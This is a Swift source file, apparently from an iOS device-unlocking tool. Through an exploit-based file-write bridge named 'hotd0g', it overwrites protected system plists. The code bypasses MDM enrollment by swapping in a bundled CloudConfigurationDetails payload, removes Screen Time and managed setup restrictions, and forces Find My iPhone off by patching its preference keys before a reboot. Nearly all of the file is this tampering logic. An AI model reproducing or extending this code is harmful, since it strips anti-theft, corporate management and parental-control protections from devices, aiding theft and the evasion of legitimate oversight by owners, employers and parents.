import Foundation

enum ExtraToolPaths {
    // hotd0g `ResolveInodeByWalk` bootstraps from `/private/var/mobile` or `/private/var` — same spelling as Accounts3.
    static let mdmCloudConfig =
        "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles/CloudConfigurationDetails.plist"
    static let mdmConfigDir =
        "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"

    static let screenTimePrefs = "/private/var/mobile/Library/Preferences/com.apple.ScreenTimeAgent.plist"
    static let mobilePreferencesDir = "/private/var/mobile/Library/Preferences"
    static let purpleBuddyManaged =
        "/private/var/mobile/Library/Managed Preferences/mobile/com.apple.purplebuddy.plist"
    static let managedPrefsDir = "/private/var/mobile/Library/Managed Preferences/mobile"
}

enum BundledPayloadLoader {
    enum LoadError: LocalizedError {
        case missing(String)

        var errorDescription: String? {
            switch self {
            case .missing(let name): return "\(name) missing from app bundle."
            }
        }
    }

    static func data(resource: String, ext: String) -> Result<Data, LoadError> {
        guard let url = Bundle.main.url(forResource: resource, withExtension: ext) else {
            return .failure(.missing("\(resource).\(ext)"))
        }
        do {
            return .success(try Data(contentsOf: url))
        } catch {
            return .failure(.missing("\(resource).\(ext)"))
        }
    }
}

/// MDM cloud config + on-device Screen Time plist deploy (hotd0g).
enum ExtraToolsDeployer {
    @MainActor
    static func runMDMBypass(log: @escaping (String) -> Void) async -> Bool {
        log(ConsumerHideLog.ExtraTools.mdmStarting)
        guard case .success(let payload) = BundledPayloadLoader.data(
            resource: "CloudConfigurationDetails",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.mdmMissingPayload)
            return false
        }
        let result = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.mdmCloudConfig,
            parentDirectory: ExtraToolPaths.mdmConfigDir,
            payload: payload,
            log: { _ in log(ConsumerHideLog.ExtraTools.mdmStepAccess) }
        )
        switch result {
        case .success:
            log(ConsumerHideLog.ExtraTools.mdmSuccess)
            return true
        case .failure(let err):
            log(ConsumerHideLog.ExtraTools.mdmFailed + ConsumerHideLog.ExtraTools.failureSuffix(err.localizedDescription))
            return false
        }
    }

    @MainActor
    static func runScreenTimeRemove(log: @escaping (String) -> Void) async -> Bool {
        log(ConsumerHideLog.ExtraTools.screenStarting)
        guard case .success(let screenPayload) = BundledPayloadLoader.data(
            resource: "com.apple.ScreenTimeAgent",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.screenMissingPayload)
            return false
        }
        guard case .success(let buddyPayload) = BundledPayloadLoader.data(
            resource: "com.apple.purplebuddy",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.screenMissingPayload)
            return false
        }

        let screenResult = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.screenTimePrefs,
            parentDirectory: ExtraToolPaths.mobilePreferencesDir,
            payload: screenPayload,
            log: { _ in log(ConsumerHideLog.ExtraTools.screenStepPrefs) }
        )
        switch screenResult {
        case .failure(let err):
            log(ConsumerHideLog.ExtraTools.screenFailed + ConsumerHideLog.ExtraTools.failureSuffix(err.localizedDescription))
            return false
        case .success:
            log(ConsumerHideLog.ExtraTools.screenAgentOK)
        }

        let buddyResult = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.purpleBuddyManaged,
            parentDirectory: ExtraToolPaths.managedPrefsDir,
            payload: buddyPayload,
            log: { _ in log(ConsumerHideLog.ExtraTools.screenStepBuddy) }
        )
        switch buddyResult {
        case .success:
            log(ConsumerHideLog.ExtraTools.screenSuccess)
            return true
        case .failure(let err):
            if case .success = screenResult {
                log(ConsumerHideLog.ExtraTools.screenPartialSuccess)
                return true
            }
            log(ConsumerHideLog.ExtraTools.screenFailed + ConsumerHideLog.ExtraTools.failureSuffix(err.localizedDescription))
            return false
        }
    }

    /// Patches standard Find My preference plists in `/private/var/mobile/Library/Preferences` to OFF via Hotd0gBridge (from V-Tool USB).
    @MainActor
    static func runForceFMIOff(log: @escaping (String) -> Void) async -> Bool {
        log("Force FMI OFF — preparing…")
        Hotd0gBridge.primeCarrierForHide()
        let connect = Hotd0gBridge.connectDict(maxAttempts: IOSVersionPolicy.hotd0gConnectMaxAttempts)
        guard connect.ok else {
            log("Force FMI OFF failed (\(connect.detail))")
            return false
        }

        let prefDir = ExtraToolPaths.mobilePreferencesDir
        let targets = [
            "\(prefDir)/com.apple.icloud.findmydeviced.FMIPAccounts.plist",
            "\(prefDir)/com.apple.icloud.findmydeviced.FMIPAccounts.notbackedup.plist",
            "\(prefDir)/com.apple.findmydeviced.plist",
        ]
        let offKeys: Set<String> = [
            "fmipActive",
            "fmipLostModeType",
            "FindMyEnabled",
            "FMIEnabled",
            "deviceFindMyEnabled",
            "isFindMyEnabled",
        ]

        var patched = 0
        for path in targets {
            let reach = Hotd0gBridge.reachForWrite(path: path, parentDir: prefDir)
            let writePath = reach.resolved.isEmpty ? path : reach.resolved
            guard reach.ok && (reach.writable || Hotd0gBridge.statusDict(path: writePath).writable),
                  let raw = try? Data(contentsOf: URL(fileURLWithPath: writePath)), !raw.isEmpty else {
                continue
            }

            var format: PropertyListSerialization.PropertyListFormat = .binary
            guard var dict = (try? PropertyListSerialization.propertyList(
                from: raw,
                options: .mutableContainersAndLeaves,
                format: &format
            )) as? [String: Any] else {
                continue
            }

            var changed = false
            for key in offKeys where dict[key] != nil {
                dict[key] = (key == "fmipLostModeType") ? 0 : false
                changed = true
            }
            if path.contains("FMIPAccounts") {
                for (k, v) in dict {
                    if var sub = v as? [String: Any] {
                        for key in offKeys where sub[key] != nil {
                            sub[key] = (key == "fmipLostModeType") ? 0 : false
                            changed = true
                        }
                        dict[k] = sub
                    }
                }
            }

            guard changed,
                  let outData = try? PropertyListSerialization.data(fromPropertyList: dict, format: format, options: 0) else {
                continue
            }
            if (try? outData.write(to: URL(fileURLWithPath: writePath), options: [])) != nil {
                patched += 1
            }
        }

        if patched > 0 {
            log("Force FMI OFF finished (\(patched) plist(s) updated) — rebooting…")
            return true
        }
        log("Force FMI OFF could not update FMI preferences.")
        return false
    }
}